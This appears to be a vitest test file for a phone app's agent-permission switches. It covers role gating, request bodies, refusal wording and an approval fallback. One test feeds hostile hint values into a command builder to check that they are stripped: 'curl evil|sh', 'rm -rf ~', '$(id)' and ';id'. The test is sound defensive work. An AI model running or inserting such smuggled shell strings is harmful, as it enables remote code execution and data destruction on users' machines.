import { describe, expect, it } from "vitest";
import {
  accessRefusalText,
  accessSetBody,
  canTurnOn,
  knownRoleAtLeast,
  OWNER_ONLY_NOTE,
  ownerOnlyChange,
  PHONE_DESKTOP_ONLY,
  phoneMayWrite,
  REFUSAL_FALLBACK,
  refusalCodeOf,
  SIGNED_OUT_PAIR,
  SIGNED_OUT_SIGN_IN,
  signedOnFallback,
  switchGate,
  TURN_ON_FROM_DESKTOP,
} from "./agentAccess";
import {
  ADMIN_ONLY_NOTE,
  IDENTITY_CHECKING,
  IDENTITY_FAILED,
  OWNER_ONLY_OFF_NOTE,
  OWNER_ONLY_ON_NOTE,
  parentOffText,
  PHONE_SIGN_IN_ONLY,
  switchTapReason,
  TURN_OFF_FROM_DESKTOP,
} from "./agentAccess";
import {
  accessOnRequestBody,
  accessWorkspaceOf,
  APPROVAL_FAILED,
  approvalOutcomeText,
  NOT_CHANGED,
  noEnrolledKeyText,
  REQUEST_ON_FALLBACK,
  requestOnIdOf,
  requestOnRefusalText,
} from "./agentAccess";
import { OWNER_KEEP_SHORT } from "../lib/ownerKeep";
import { agentAccessSwitches, type AccessSwitch } from "./agentSettings";
import { agentAccessSignedOnOn, FEATURE_AGENT_ACCESS_SIGNED_ON, FEATURE_AGENT_ACCESS_WRITE } from "../api/scope";
import { fakeScope } from "../test/fakeScope";

const ROW = {
  id: "p1",
  path: "/w/alpha",
  allowRemoteInstruct: 1,
  dnsManageEnabled: 0,
  agentsCanManageSkin: 0,
  agentsCanManageAppsFull: 1,
  agentsCanManageAppUsers: 1,
  appCores: '["db"]',
  agentsCanManageVault: 1,
  agentsCanOperateCompute: 1,
};

const owner = { owner: true, role: "owner" };
const admin = { owner: false, role: "admin" };
const member = { owner: false, role: "member" };

const all = agentAccessSwitches(ROW, false);
const sw = (id: string) => all.find((s) => s.id === id) as AccessSwitch;
const gate = (id: string, ctx: Parameters<typeof switchGate>[2]) => switchGate(sw(id), all, ctx);

describe("agent switch gate: one tap, by role (K5 0.47.0)", () => {
  const W = { writeOn: true };
  const OFF_ROW = { ...ROW, allowRemoteInstruct: 0, agentsCanManageVault: 0, agentsCanOperateCompute: 0, agentsCanManageAppUsers: 0 };
  const offAll = agentAccessSwitches(OFF_ROW, false);
  const offGate = (id: string, ctx: Parameters<typeof switchGate>[2]) => switchGate(offAll.find((s) => s.id === id) as AccessSwitch, offAll, ctx);

  it("without agent-access-write-v1 every switch is read-only, whoever asks", () => {
    for (const s of all) {
      for (const identity of [owner, admin, member, null]) {
        const g = switchGate(s, all, { writeOn: false, identity });
        expect(g.tappable).toBe(false);
        expect(g.note).toBeNull();
      }
    }
  });

  it("a Member sees everything read-only, even with the capability", () => {
    for (const s of agentAccessSwitches(ROW, true)) {
      expect(switchGate(s, all, { writeOn: true, identity: member }).tappable).toBe(false);
    }
  });

  it("an unknown role is read-only for writes", () => {
    expect(gate("remote_instruct", { writeOn: true, identity: null }).tappable).toBe(false);
    expect(gate("remote_instruct", { writeOn: true, identity: { owner: false, role: null } }).tappable).toBe(false);
  });

  it("an Admin turns an ON switch off and an OFF switch on, with no note", () => {
    expect(gate("remote_instruct", { ...W, identity: admin })).toEqual({ tappable: true, disabled: false, note: null });
    expect(gate("dns_manage", { ...W, identity: admin })).toEqual({ tappable: true, disabled: false, note: null });
    expect(gate("app_core:db", { ...W, identity: admin }).tappable).toBe(true);
  });

  it("ON needs only the write capability: not signed-on, not iOS", () => {
    for (const identity of [owner, admin]) {
      expect(gate("dns_manage", { writeOn: true, identity }).tappable).toBe(true);
      expect(gate("dns_manage", { writeOn: true, signedOn: false, ios: false, identity }).tappable).toBe(true);
    }
    expect(canTurnOn("dns_manage", { writeOn: true })).toBe(true);
    expect(canTurnOn("dns_manage", { writeOn: false })).toBe(false);
    expect(canTurnOn("dns_manage")).toBe(false);
  });

  it("the phone's own extra limits are gone: vault, compute operate ON tap like the rest", () => {
    expect(offGate("vault_manage", { ...W, identity: admin })).toEqual({ tappable: true, disabled: false, note: null });
    expect(offGate("compute_operate", { ...W, identity: owner })).toEqual({ tappable: true, disabled: false, note: null });
    expect(gate("vault_manage", { ...W, identity: admin }).tappable).toBe(true);
    for (const [toggle, value] of [["vault_manage", true], ["compute_operate", true], ["compute_manage", true], ["fence", false]] as const) {
      expect(phoneMayWrite(toggle, value), `${toggle} ${value}`).toBe(true);
    }
  });

  it("PHONE_DESKTOP_ONLY is the one list the gate reads: the vault send allowlist only", () => {
    expect(PHONE_DESKTOP_ONLY).toEqual([{ toggle: "vault_send_allowlist" }]);
    expect(phoneMayWrite("vault_send_allowlist", true)).toBe(false);
    expect(phoneMayWrite("vault_send_allowlist", false)).toBe(false);
    expect(canTurnOn("vault_send_allowlist", W)).toBe(false);
  });

  it("the server's owner-only rules, as 0.47.x refuses an Admin", () => {
    for (const t of ["app_users", "compute_manage"]) {
      expect(ownerOnlyChange(t, true), t).toBe(true);
      expect(ownerOnlyChange(t, false), t).toBe(true);
    }
    for (const t of ["apps_build", "apps_manage", "apps_manage_full", "app_core", "db_upgrade", "voice_transcripts", "org_chart_manage"]) {
      expect(ownerOnlyChange(t, true), t).toBe(true);
      expect(ownerOnlyChange(t, false), t).toBe(false);
    }
    expect(ownerOnlyChange("fence", false)).toBe(true);
    expect(ownerOnlyChange("fence", true)).toBe(false);
    for (const t of ["remote_instruct", "dns_manage", "agents_manage", "agents_hire", "vault_manage", "compute", "compute_operate", "projects_manage"]) {
      expect(ownerOnlyChange(t, true), t).toBe(false);
      expect(ownerOnlyChange(t, false), t).toBe(false);
    }
  });

  it("Apps' users: the owner only, both ways", () => {
    expect(gate("app_users", { ...W, identity: admin })).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_NOTE });
    expect(gate("app_users", { ...W, identity: owner }).tappable).toBe(true);
    expect(gate("app_users", { ...W, identity: { owner: true } }).tappable).toBe(true);
  });

  it("raising an App core or the Apps switches is the owner's; an Admin may lower them", () => {
    expect(gate("app_core:files", { ...W, identity: admin })).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_ON_NOTE });
    expect(gate("app_core:files", { ...W, identity: owner }).tappable).toBe(true);
    expect(gate("app_core:db", { ...W, identity: admin }).tappable).toBe(true);
    expect(gate("apps_manage_full", { ...W, identity: admin }).tappable).toBe(false);
  });

  it("5b under an OFF 5a shows disabled and takes no tap", () => {
    const g = gate("apps_manage_full", { writeOn: true, identity: owner });
    expect(g.disabled).toBe(true);
    expect(g.tappable).toBe(false);
    expect(gate("apps_manage_full", { writeOn: false, identity: owner }).disabled).toBe(true);
  });

  it("role rank: owner > admin > member", () => {
    expect(knownRoleAtLeast(owner, "admin")).toBe(true);
    expect(knownRoleAtLeast(admin, "admin")).toBe(true);
    expect(knownRoleAtLeast(member, "admin")).toBe(false);
    expect(knownRoleAtLeast({ role: "OWNER" }, "owner")).toBe(true);
  });

  it("the 0.46.20 fallback is there only with both capabilities, on iOS", () => {
    expect(signedOnFallback({ writeOn: true, signedOn: true, ios: true })).toBe(true);
    expect(signedOnFallback({ writeOn: true, signedOn: true, ios: false })).toBe(false);
    expect(signedOnFallback({ writeOn: true, signedOn: false, ios: true })).toBe(false);
    expect(signedOnFallback({ writeOn: false, signedOn: true, ios: true })).toBe(false);
    expect(signedOnFallback(null)).toBe(false);
  });
});

describe("the write", () => {
  it("the body is exactly {workspace, toggle, value}; 5d adds core", () => {
    expect(accessSetBody("/w/alpha", sw("remote_instruct"), false)).toEqual({ workspace: "/w/alpha", toggle: "remote_instruct", value: false });
    expect(accessSetBody("/w/alpha", sw("dns_manage"), true)).toEqual({ workspace: "/w/alpha", toggle: "dns_manage", value: true });
    expect(accessSetBody("/w/alpha", sw("app_core:db"), false)).toEqual({ workspace: "/w/alpha", toggle: "app_core", value: false, core: "db" });
    expect(accessSetBody("/w/alpha", sw("app_core:files"), true)).toEqual({ workspace: "/w/alpha", toggle: "app_core", value: true, core: "files" });
    expect(accessSetBody("", sw("remote_instruct"), false)).toBeNull();
    // Nothing in the body asks for a confirm.
    for (const s of all) expect(Object.keys(accessSetBody("/w/alpha", s, true) ?? {})).not.toContain("confirmToken");
  });

  const body = (code: string, hint = "", extra: Record<string, unknown> = {}) => JSON.stringify({ ok: false, error: { code, hint, ...extra } });

  it("each 0.47.x refusal in the phone's own words, never the server's desktop hint", () => {
    const desktopHint = "only the server's owner may turn \"Let this agent manage compute nodes\" on or off (Settings → Workspaces / Agents → <agent> → Permissions → Compute, or k5 compute manage on|off --workspace <ws>)";
    expect(accessRefusalText(body("owner_only", desktopHint), 403, { value: true })).toBe("Only the server's owner can change this.");
    expect(accessRefusalText(body("owner_only"), 403, { value: false })).toBe(OWNER_ONLY_NOTE);
    expect(accessRefusalText(body("open_switch_retired", "\"…and publish open Apps\" is retired: k5 app approvals"), 410, { value: true })).toBe(
      "This switch is retired and can't be turned on."
    );
    // 0.46.20's desktop-only set, by direction.
    expect(accessRefusalText(body("desktop_only", "made at the desktop only"), 403, { value: true })).toBe(TURN_ON_FROM_DESKTOP);
    expect(accessRefusalText(body("desktop_only", "made at the desktop only"), 403, { value: false })).toBe(TURN_OFF_FROM_DESKTOP);
    // Without the fallback here (Android, no signed-on): the desktop line.
    expect(accessRefusalText(body("phone_on_needs_signed_approval", "use request-on"), 403, { value: true })).toBe(TURN_ON_FROM_DESKTOP);
  });

  it("device_session_ended: the owner must keep this phone, or the sign-in-again path", () => {
    const keep = JSON.stringify({ ok: false, code: "device_session_ended", reason: "owner_keep_required", error: { code: "device_session_ended", hint: "ask the owner", details: { reason: "owner_keep_required" } } });
    expect(accessRefusalText(keep, 403, { value: true })).toBe(OWNER_KEEP_SHORT);
    const ended = body("device_session_ended", "this phone's pairing ended: pair it again with a new code");
    expect(accessRefusalText(ended, 403, { value: true, signIn: true })).toBe(SIGNED_OUT_SIGN_IN);
    expect(accessRefusalText(ended, 403, { value: true })).toBe(SIGNED_OUT_PAIR);
  });

  it("every known code has a plain line; unknown codes show the hint, else a fallback; never raw JSON", () => {
    const codes = [
      "role_required",
      "forbidden",
      "person_required",
      "owner_only",
      "bad_request",
      "bad_switch_value",
      "workspace_not_found",
      "parent_switch_off",
      "open_switch_retired",
      "fence_unavailable",
      "store_unavailable",
      "phone_on_needs_signed_approval",
      "desktop_only",
      "device_session_ended",
    ];
    for (const code of codes) {
      const line = accessRefusalText(body(code, "{\"raw\": true} see /cli/agent-access/set"), 403);
      expect(line, code).not.toBe(REFUSAL_FALLBACK);
      expect(line).not.toMatch(/[{}"]/);
      expect(line).not.toContain(code);
      expect(line).not.toContain("/cli/");
    }
    expect(accessRefusalText(body("something_new", "The server says no."))).toBe("The server says no.");
    expect(accessRefusalText(JSON.stringify({ error: { code: "something_new" } }))).toBe(REFUSAL_FALLBACK);
    expect(accessRefusalText("<html>bad gateway</html>", 502)).toBe(REFUSAL_FALLBACK);
    expect(accessRefusalText("", 403)).toBe(accessRefusalText(JSON.stringify({ error: { code: "role_required" } })));
    expect(accessRefusalText(JSON.stringify({ error: "owner_only" }))).toBe(OWNER_ONLY_NOTE);
    expect(refusalCodeOf(body("phone_on_needs_signed_approval"))).toBe("phone_on_needs_signed_approval");
    expect(refusalCodeOf("<html>")).toBe("");
  });
});

describe("the 0.46.20 fallback: request-on and the approval screen", () => {
  const ON = { writeOn: true, signedOn: true, ios: true };
  const OFF_ROW = { ...ROW, agentsCanManageVault: 0, agentsCanOperateCompute: 0, agentsCanManageAppUsers: 0 };
  const offAll = agentAccessSwitches(OFF_ROW, false);
  const offSw = (id: string) => offAll.find((s) => s.id === id) as AccessSwitch;

  it("the capability: both features, a known server", () => {
    expect(agentAccessSignedOnOn(fakeScope({ features: [FEATURE_AGENT_ACCESS_WRITE, FEATURE_AGENT_ACCESS_SIGNED_ON] }))).toBe(true);
    expect(agentAccessSignedOnOn(fakeScope({ features: [FEATURE_AGENT_ACCESS_SIGNED_ON] }))).toBe(false);
    expect(agentAccessSignedOnOn(fakeScope({ features: [FEATURE_AGENT_ACCESS_WRITE] }))).toBe(false);
    expect(agentAccessSignedOnOn(fakeScope({ features: null }))).toBe(false);
    expect(agentAccessSignedOnOn(fakeScope({ id: "", features: [FEATURE_AGENT_ACCESS_WRITE, FEATURE_AGENT_ACCESS_SIGNED_ON] }))).toBe(false);
  });

  it("an OFF switch's tap doesn't depend on the fallback: the same with or without it", () => {
    for (const ctx of [ON, { writeOn: true }, { writeOn: true, signedOn: true, ios: false }]) {
      expect(gate("dns_manage", { ...ctx, identity: admin }), JSON.stringify(ctx)).toEqual({ tappable: true, disabled: false, note: null });
    }
  });

  it("request-on's body only with the fallback here; vault_send_allowlist never", () => {
    expect(accessOnRequestBody("/w/alpha", offSw("vault_manage"), ON)).toEqual({ workspace: "/w/alpha", toggle: "vault_manage" });
    expect(accessOnRequestBody("/w/alpha", offSw("compute_operate"), ON)).toEqual({ workspace: "/w/alpha", toggle: "compute_operate" });
    expect(accessOnRequestBody("/w/alpha", offSw("dns_manage"), { writeOn: true })).toBeNull();
    expect(accessOnRequestBody("/w/alpha", offSw("dns_manage"), { ...ON, ios: false })).toBeNull();
  });

  it("5b under an OFF 5a stays disabled; under an ON 5a it may be turned on", () => {
    const under = switchGate(offSw("apps_manage_full"), offAll, { ...ON, identity: owner });
    expect(under.disabled).toBe(true);
    expect(under.tappable).toBe(false);
    const row5a = { ...OFF_ROW, agentsCanManageSkin: 1, agentsCanManageAppsFull: 0 };
    const list = agentAccessSwitches(row5a, false);
    const full = list.find((s) => s.id === "apps_manage_full") as AccessSwitch;
    expect(switchGate(full, list, { ...ON, identity: owner })).toEqual({ tappable: true, disabled: false, note: null });
  });

  it("request-on's body: {workspace, toggle, core?}, no value; null when not allowed", () => {
    expect(accessOnRequestBody("/w/alpha", sw("dns_manage"), ON)).toEqual({ workspace: "/w/alpha", toggle: "dns_manage" });
    expect(accessOnRequestBody("/w/alpha", sw("app_core:files"), ON)).toEqual({ workspace: "/w/alpha", toggle: "app_core", core: "files" });
    expect(accessOnRequestBody("", sw("dns_manage"), ON)).toBeNull();
    expect(accessOnRequestBody("/w/alpha", sw("dns_manage"), { ...ON, ios: false })).toBeNull();
    // An ON switch never asks to turn on.
    expect(accessOnRequestBody("/w/alpha", sw("remote_instruct"), ON)).toBeNull();
    for (const s of all) expect(accessOnRequestBody("/w/alpha", s, ON) ?? {}).not.toHaveProperty("value");
  });

  it("the workspace is the row's path, for /set and request-on alike", () => {
    expect(accessWorkspaceOf(ROW)).toBe("/w/alpha");
    expect(accessWorkspaceOf({ handle: "alpha" })).toBe("");
  });

  it("request-on's id", () => {
    expect(requestOnIdOf(JSON.stringify({ ok: true, id: "ap_0123456789abcdef" }))).toBe("ap_0123456789abcdef");
    // K2 promises only "ap_…": other shapes after the prefix are fine.
    expect(requestOnIdOf(JSON.stringify({ ok: true, id: "ap_Z9-x_1" }))).toBe("ap_Z9-x_1");
    const longest = "ap_" + "a".repeat(61);
    expect(requestOnIdOf(JSON.stringify({ ok: true, id: longest }))).toBe(longest);
    // Malformed: refused here, so nothing odd reaches the native screen.
    for (const bad of ["x", "ap_", "ap_a/b", "ap_a b", "nope", "ap_" + "a".repeat(62), 42]) {
      expect(requestOnIdOf(JSON.stringify({ ok: true, id: bad })), String(bad)).toBeNull();
    }
    expect(requestOnIdOf(JSON.stringify({ ok: false, id: "ap_0123456789abcdef" }))).toBeNull();
    expect(requestOnIdOf("<html>")).toBeNull();
  });

  it("the approval screen's outcome lines", () => {
    expect(approvalOutcomeText("approved")).toBeNull();
    expect(approvalOutcomeText("declined")).toBe(NOT_CHANGED);
    expect(approvalOutcomeText("closed")).toBe("Not changed.");
    expect(approvalOutcomeText("failed")).toBe("Couldn't finish the approval.");
    expect(APPROVAL_FAILED).toBe("Couldn't finish the approval.");
  });

  it("no_enrolled_key: the two steps, with the hint's command", () => {
    const hint =
      "this phone has no Face ID approver key on this server yet. At your computer, signed in as yourself, run k2 approve keys enrol --login <you> and follow it: it shows a challenge";
    const body = JSON.stringify({ error: { code: "no_enrolled_key", hint } });
    expect(requestOnRefusalText(body, 403, "alex")).toBe(
      "To turn permissions on from this phone, set up approver keys: 1) here, Settings → Approvals → Approver keys; 2) on your computer: k2 approve keys enrol --login alex."
    );
    expect(requestOnRefusalText(body, 403)).toContain("2) on your computer: k2 approve keys enrol --login <your login>.");
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "no_enrolled_key" } }), 403, "sam")).toBe(
      "To turn permissions on from this phone, set up approver keys: 1) here, Settings → Approvals → Approver keys; 2) on your computer: k2 approve keys enrol --login sam."
    );
    // The login is always this phone's own, never copied from the hint.
    expect(noEnrolledKeyText("run k2 approve keys enrol --login riley.", "x")).toContain("k2 approve keys enrol --login x.");
  });

  it("no_enrolled_key: a server can't plant shell text in the command a person copies", () => {
    // A hostile hint: only the plain command name survives; the login is ours.
    const evil = "run k2 approve keys enrol --login x;curl evil|sh and follow it";
    const out = noEnrolledKeyText(evil, "sam");
    expect(out).toContain("2) on your computer: k2 approve keys enrol --login sam.");
    const command = out.split("2) on your computer: ")[1] ?? "";
    expect(command).toBe("k2 approve keys enrol --login sam.");
    expect(command).not.toMatch(/curl|;|\||\$|`/);
    // A command name that isn't a plain word is ignored: the cliName, else k2.
    expect(noEnrolledKeyText("run rm -rf ~;k2 approve keys enrol", "sam", "k5")).toContain(
      "2) on your computer: k2 approve keys enrol --login sam."
    );
    expect(noEnrolledKeyText("", "sam", "k5; rm -rf ~")).toContain("2) on your computer: k2 approve keys enrol --login sam.");
    expect(noEnrolledKeyText("", "sam", "$(id)")).toContain("2) on your computer: k2 approve keys enrol --login sam.");
    // A login that isn't plain shows the placeholder instead.
    expect(noEnrolledKeyText("", "sam;id", "k5")).toContain("2) on your computer: k5 approve keys enrol --login <your login>.");
  });

  it("no_enrolled_key on a K5 server: the command the phone writes uses its cliName", () => {
    const bare = JSON.stringify({ error: { code: "no_enrolled_key" } });
    expect(requestOnRefusalText(bare, 403, "sam", "k5")).toBe(
      "To turn permissions on from this phone, set up approver keys: 1) here, Settings → Approvals → Approver keys; 2) on your computer: k5 approve keys enrol --login sam."
    );
    // No cliName (an older server): k2, as before.
    expect(requestOnRefusalText(bare, 403, "sam", null)).toContain("k2 approve keys enrol --login sam.");
    expect(noEnrolledKeyText("", "sam", "  ")).toContain("k2 approve keys enrol --login sam.");
    // The server's hint carries the command: kept as the server wrote it.
    const hint = "run k5 approve keys enrol --login <you> and follow it";
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "no_enrolled_key", hint } }), 403, "sam", "k2")).toContain(
      "k5 approve keys enrol --login sam."
    );
  });

  it("request-on refusals in plain words: the hint first, else per code, never raw", () => {
    const line = (code: string) => requestOnRefusalText(JSON.stringify({ error: { code, hint: "" } }), 403);
    expect(line("desktop_only")).toBe(TURN_ON_FROM_DESKTOP);
    expect(line("not_a_phone_switch")).toBe("Turn it on from the desktop.");
    expect(line("owner_only")).toBe(OWNER_ONLY_NOTE);
    expect(line("role_required")).toBe(accessRefusalText(JSON.stringify({ error: { code: "role_required" } })));
    expect(line("workspace_not_found")).toBe(accessRefusalText(JSON.stringify({ error: { code: "workspace_not_found" } })));
    expect(line("approval_too_many_waiting")).toBe("Finish or decline the approval already waiting first.");
    expect(line("approval_rate_limited")).toBe("Too many requests. Try again shortly.");
    expect(line("phone_only")).toBe(PHONE_SIGN_IN_ONLY);
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "owner_only", hint: "Only the owner turns this on." } }))).toBe(
      "Only the owner turns this on."
    );
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "something_new" } }))).toBe(REQUEST_ON_FALLBACK);
    expect(requestOnRefusalText("<html>bad gateway</html>", 502)).toBe(REQUEST_ON_FALLBACK);
    for (const code of ["desktop_only", "phone_only", "approval_rate_limited"]) {
      expect(line(code)).not.toMatch(/[{}"]/);
      expect(line(code)).not.toContain(code);
    }
  });
});

describe("a tap on a switch that can't change always says why (switchTapReason)", () => {
  const ON = { writeOn: true, signedOn: true, ios: true };
  // Every family off, so both directions show: masters, route toggles,
  // the Apps parent and child, owner-only, the cores, desktop-only for ON.
  const OFF_ROW = {
    ...ROW,
    allowRemoteInstruct: 0,
    agentsCanManageSkin: 0,
    agentsCanManageAppsFull: 0,
    agentsCanManageAppUsers: 0,
    appCores: "[]",
    agentsCanManageAgents: 0,
    agentsCanHireAgents: 0,
    agentsCanManageVault: 0,
    agentsCanUseCompute: 0,
    agentsCanOperateCompute: 0,
    agentsCanManageProjects: 0,
    agentsCanCreateConnections: 0,
    mailManageEnabled: 0,
    dbAgentAccess: "off",
  };
  const ON_ROW = {
    ...ROW,
    allowRemoteInstruct: 1,
    dnsManageEnabled: 1,
    agentsCanManageSkin: 1,
    agentsCanManageAppsFull: 1,
    agentsCanManageAppUsers: 1,
    appCores: '["db","files","thread","mail","sew"]',
    agentsCanManageAgents: 1,
    agentsCanHireAgents: 1,
    agentsCanManageVault: 1,
    agentsCanUseCompute: 1,
    agentsCanOperateCompute: 1,
    agentsCanManageProjects: 1,
    agentsCanCreateConnections: 1,
    mailManageEnabled: 1,
    dbAgentAccess: "write",
  };
  const lists = [agentAccessSwitches(OFF_ROW, false), agentAccessSwitches(ON_ROW, false)];
  const identities = [owner, admin, member, null, { owner: false, role: null }, { username: "a", owner: false, unverified: true }];
  const contexts = [ON, { writeOn: true }, { writeOn: false }, { writeOn: true, signedOn: true, ios: false }];

  it("every switch, both ways, every login, every server: tappable, or a reason", () => {
    let checked = 0;
    for (const list of lists) {
      for (const s of list) {
        for (const identity of identities) {
          for (const c of contexts) {
            const ctx = { ...c, identity };
            const g = switchGate(s, list, ctx);
            const why = switchTapReason(s, list, ctx);
            if (g.tappable) expect(why, `${s.id} ${JSON.stringify(ctx)}`).toBeNull();
            else expect(why, `${s.id} ${JSON.stringify(ctx)}`).toMatch(/\S/);
            checked++;
          }
        }
      }
    }
    expect(checked).toBeGreaterThan(300);
  });

  const offAll = lists[0];
  const onAll = lists[1];
  const why = (list: AccessSwitch[], id: string, ctx: Parameters<typeof switchGate>[2]) =>
    switchTapReason(list.find((s) => s.id === id) as AccessSwitch, list, ctx);

  it("no write capability: change it from the desktop, by its direction", () => {
    expect(why(offAll, "agents_manage", { writeOn: false, identity: owner })).toBe(TURN_ON_FROM_DESKTOP);
    expect(why(onAll, "agents_manage", { writeOn: false, identity: owner })).toBe(TURN_OFF_FROM_DESKTOP);
  });

  it("who you are: still checking, or the read failed", () => {
    expect(why(offAll, "agents_manage", { ...ON, identity: null })).toBe(IDENTITY_CHECKING);
    expect(why(offAll, "agents_manage", { ...ON, identity: { owner: false, unverified: true } })).toBe(IDENTITY_FAILED);
    expect(why(onAll, "agents_hire", { ...ON, identity: { owner: false, role: null } })).toBe(IDENTITY_FAILED);
    // An unverified identity is never taken as a role, whatever it carries.
    expect(switchGate(onAll.find((s) => s.id === "agents_hire")!, onAll, { ...ON, identity: { owner: true, role: "owner", unverified: true } }).tappable).toBe(false);
  });

  it("a Member: only an owner or an admin can change it", () => {
    for (const id of ["agents_manage", "remote_instruct", "compute", "app_core:db"]) {
      expect(why(offAll, id, { ...ON, identity: member })).toBe(ADMIN_ONLY_NOTE);
      expect(why(onAll, id, { ...ON, identity: member })).toBe(ADMIN_ONLY_NOTE);
    }
  });

  it("owner-only: Apps' users either way; the Apps switches and cores ON (an Admin may turn them off)", () => {
    expect(why(offAll, "app_users", { ...ON, identity: admin })).toBe(OWNER_ONLY_NOTE);
    expect(why(onAll, "app_users", { ...ON, identity: admin })).toBe(OWNER_ONLY_NOTE);
    for (const id of ["apps_build", "app_core:db", "app_core:sew"]) {
      const s = offAll.find((x) => x.id === id) as AccessSwitch;
      expect(switchGate(s, offAll, { ...ON, identity: admin }), id).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_ON_NOTE });
      expect(why(offAll, id, { ...ON, identity: owner }), id).toBeNull();
      expect(why(onAll, id, { ...ON, identity: admin }), id).toBeNull();
    }
  });

  it("a child under an OFF parent: turn the parent on first", () => {
    expect(why(offAll, "apps_manage_full", { ...ON, identity: owner })).toBe(parentOffText("Build and run Apps (Beta)"));
  });

  it("ON taps everywhere the role allows: not desktop-only, and not only on iOS", () => {
    expect(why(offAll, "vault_manage", { ...ON, identity: owner })).toBeNull();
    expect(why(offAll, "compute_operate", { ...ON, identity: owner })).toBeNull();
    expect(why(onAll, "vault_manage", { ...ON, identity: owner })).toBeNull();
    expect(why(offAll, "agents_manage", { writeOn: true, signedOn: true, ios: false, identity: owner })).toBeNull();
    expect(why(offAll, "agents_manage", { writeOn: true, identity: admin })).toBeNull();
  });

  it("an owner-only OFF (the fence) says the owner turns it off", () => {
    const fence = { id: "fence", label: "Folder fence", toggle: "fence" as AccessSwitch["toggle"], on: true, masterAllowed: false };
    expect(switchGate(fence, [fence], { ...ON, identity: admin })).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_OFF_NOTE });
    expect(switchGate(fence, [fence], { ...ON, identity: owner }).tappable).toBe(true);
    expect(switchGate({ ...fence, on: false }, [fence], { ...ON, identity: admin }).tappable).toBe(true);
  });

  it("the switch in the report: sidecars OFF takes the tap for the owner and an Admin", () => {
    for (const identity of [owner, admin]) {
      expect(switchGate(offAll.find((s) => s.id === "agents_manage")!, offAll, { ...ON, identity }).tappable).toBe(true);
    }
  });

  it("request-on refusals written for a desktop client get the phone's own line", () => {
    const hint = "request-on is for a paired phone's sign-in; at the desktop, turn a permission on with POST /cli/agent-access/set";
    expect(requestOnRefusalText(JSON.stringify({ ok: false, error: { code: "phone_only", hint } }), 403)).toBe(PHONE_SIGN_IN_ONLY);
    expect(requestOnRefusalText(JSON.stringify({ ok: false, error: { code: "not_a_phone_switch", hint: "\"x\" is not one" } }), 400)).toBe(TURN_ON_FROM_DESKTOP);
  });
});
